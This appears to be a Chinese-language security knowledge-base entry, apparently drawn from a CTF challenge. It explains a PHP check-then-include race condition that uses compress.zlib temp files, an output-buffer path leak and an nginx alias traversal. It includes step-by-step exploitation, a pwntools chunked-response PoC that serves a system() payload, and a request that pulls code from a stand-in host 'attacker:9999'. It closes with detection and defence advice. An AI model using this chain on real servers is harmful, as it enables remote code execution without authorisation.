---
id: web-php-file-inclusion-check-then-include-toctou-zlib-temp-race
title: PHP 检查-包含 TOCTOU：file_get_contents 查 '<?' 后 include 同一用户可控流，compress.zlib 临时文件 + 输出缓冲泄露沙箱路径竞争执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: php-check-then-include-toctou-zlib-temp-race
tags:
- php
- file-inclusion
- toctou
- race
- compress.zlib
- temp-file
- output-buffer
- nginx-alias
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1226
  verified_at: '2026-12-14T06:58:32+08:00'
  notes: 已对照原文核对：file_get_contents 查 '<?' 后 include 同一参数的双读 TOCTOU、compress.zlib STREAM_WILL_CAST→php_stream_fopen_tmpfile 临时文件、超长 name 溢出输出缓冲泄露沙箱路径、nginx alias 缺尾斜杠列目录、chunked 服务先垃圾后 PHP 的两时间窗竞争均与原文一致；无来源/URL 泄漏字段；图片为外链未落盘按正文核对
url: /docs/web/php/file-inclusion/web-php-file-inclusion-check-then-include-toctou-zlib-temp-race/
draft: false
kb_aliases:
- 检查-包含竞争
- file_get_contents include 时间窗
- compress.zlib 临时文件包含
- 长 name 输出缓冲泄露路径
- check-then-include TOCTOU
---

## 一句话结论

当 PHP 代码先 `file_get_contents($url)` 检查内容不含 `<?`、再对**同一个用户可控 URL** 执行 `include_once` 时，检查与使用是两次独立读取，构成 TOCTOU：攻击者用 `compress.zlib://http://`（或 ftp）让 PHP 把远程流物化为沙箱内的临时文件，保持连接让文件持续存在/写入，再用超长 `name` 溢出输出缓冲提前拿到随机沙箱路径、经 nginx alias 越权列目录拿到临时文件名，最后让检查读到无 `<?` 的垃圾、包含读到 PHP 代码，竞争多次即可执行任意代码。

## 原理

- **检查与使用分离**：`stripos(file_get_contents($_POST['file']), '<?') === false` 与 `include_once($_POST['file'])` 对同一输入各打开一次；两次读取之间内容可以不同，因此该"WAF"本质上只是时间窗竞争。
- **compress.zlib 强制物化临时文件**：`compress.zlib://http://...` 打开流时带有 `STREAM_MUST_SEEK`/`STREAM_WILL_CAST` 标志，PHP 会调用 `php_stream_fopen_tmpfile()` 在 `TMPDIR` 下创建 `php` 随机名临时文件来承接（解压后的）数据；应用通过 `putenv('TMPDIR=<web 目录>/files/<随机沙箱>')` 把临时目录指向自己的随机沙箱，于是攻击者内容落在一个已知父目录下的临时文件里，且连接保持时文件持续存在/可写。
- **输出缓冲泄露沙箱路径**：代码在检查前 `echo 'Hello '.$_POST['name'].' your sandbox: '.$rand_dir`；正常要等脚本结束才回显，但传入超过输出缓冲（约 8KB）的 `name` 会让响应提前刷出，从而在请求仍阻塞于流读取时读到随机沙箱路径。
- **列临时文件名**：nginx 配置 `location /.well-known { alias /var/www/html/well-known/; autoindex on; }` 缺少尾斜杠，请求 `/.well-known../files/<沙箱>/` 可穿越到沙箱目录并列出 `phpXXXXXX` 临时文件名（alias off-by-slash）。
- **竞争包含**：用第一个请求（或长连接/大文件/慢速 FTP 控制速度）让临时文件长时间存活，第二个请求以 `file=files/<沙箱>/phpXXXXXX` 进入同一段"检查后包含"逻辑；让临时文件内容在"无 `<?` 的垃圾"与"含 `<?` 的 PHP"之间快速切换，使检查读到的时刻无 `<?`、包含读到的时刻已是 PHP。两个时间窗都要抢（路径获取与内容切换），因此需要脚本多轮重试提高命中率。
- **为什么最终能执行**：包含的是本地临时文件路径（不再依赖远程 URL），内容为攻击者写入的 `<?php system(...); ?>`，`include_once` 直接执行；应用以 Web 进程权限运行。

## 触发条件

- PHP 代码存在"先读内容检查、再 include 同一用户可控输入"的检查-使用分离逻辑，且输入支持 URL wrapper（`allow_url_fopen` 开启、`compress.zlib` 可用）；
- 应用把 `TMPDIR` 指向 Web 可访问/可列出的目录（或临时目录路径可预测/可枚举）；
- 存在 nginx alias off-by-slash + autoindex 之类的目录列举配置错误（或其它能拿到临时文件名的通道）；
- 攻击者能控制远程流的返回内容与速度（大文件/长连接/慢速 FTP），以维持临时文件存活并切换内容；
- 目标无其它机制在 include 前再次校验同一内容。

## 利用步骤

1. 定位检查-包含逻辑（`file_get_contents` 查关键字后 `include` 同一参数），确认参数接受 wrapper。
2. 用 `compress.zlib://http://attacker:9999` 让 PHP 在沙箱 `TMPDIR` 下创建临时文件；远程服务按 chunked 分块先发垃圾数据（不含 `<?`），保持连接。
3. 构造超长 `name`（如 8KB+）发送同一请求，使 `echo` 提前刷出，从响应中读出随机沙箱路径 `files/<hex>`。
4. 通过 nginx alias 越权列目录 `/.well-known../files/<沙箱>/` 得到 `phpXXXXXX` 临时文件名。
5. 发送第二个请求 `file=files/<沙箱>/phpXXXXXX`：检查阶段临时文件内容为垃圾（通过），包含阶段远程流已追加 `<?php ... ?>`（执行）。
6. 用脚本调整延迟与数据大小反复竞争，命中后拿到命令执行。

## PoC

远程 chunked 服务骨架（先垃圾、后 PHP，保持连接）：

```python
from pwn import *
def send_chunk(l, data):
    l.send('{}\r\n{}\r\n'.format(hex(len(data))[2:], data))
while True:
    l = listen(9999); l.wait_for_connection()
    l.recvuntil('\r\n\r\n')
    l.send('HTTP/1.1 200 OK\r\nContent-Type: exploit/x\r\nConnection: close\r\nTransfer-Encoding: chunked\r\n\r\n')
    send_chunk(l, 'X'.ljust(8192, 'X'))                       # 检查阶段：无 <?
    send_chunk(l, '<?php system("/readflag"); exit(); /*'.ljust(8192, 'b'))
    send_chunk(l, 'c*/'.rjust(8192, 'c'))
    l.send('0\r\n\r\n\r\n'); l.close()
```

请求骨架（超长 name 提前泄露沙箱路径）：

```http
POST / HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: <len>

file=compress.zlib://http://attacker:9999&name=<8KB+ 填充>
```

列目录：`GET /.well-known../files/<沙箱>/`；随后 `file=files/<沙箱>/phpXXXXXX` 竞争包含。

## 变体与关联

- 变体：`compress.zlib://ftp://` 配合限速控制临时文件存活时间；用大文件自然延长传输窗口。
- 关联：[[web-php-deserialization-zlib-temp-file-windows-trailing-dot-phar]]（同一个 compress.zlib 临时文件物化原语，用于 Windows/phar 反序列化）；[[web-generic-file-inclusion-nginx-alias-off-by-slash-traversal]]（本链的目录列举步骤）；[[web-php-file-inclusion-quoted-printable-crash-tmp-upload-persist-lfi]]（临时文件驻留与包含的另一路线）；[[web-python-ssti-double-read-race-send-read-waf-bypass]]（同类"检查/使用两次读取"竞争思路）。
- 边界：一次读取后对同一变量做检查与包含、禁用远程 wrapper、临时目录不可列、修复 nginx alias、或检查与包含之间内容不可变时链失效。

## 检测与防御

- 检测：请求参数出现 `compress.zlib://`、`php://` 等 wrapper；同一参数先读后包含的代码模式；`/.well-known../` 等 alias 穿越请求；TMPDIR/沙箱目录被异常列目录；`phpXXXXXX` 临时文件被 include。
- 防御：只读取一次到变量并对同一份字节做检查与包含（或对包含内容做白名单）；禁止不必要的 URL wrapper（`allow_url_include=Off`、限制 `compress.zlib`）；随机目录不回显、不可列；修复 nginx alias 尾斜杠并关闭 autoindex；包含前用 `realpath` 限定范围。
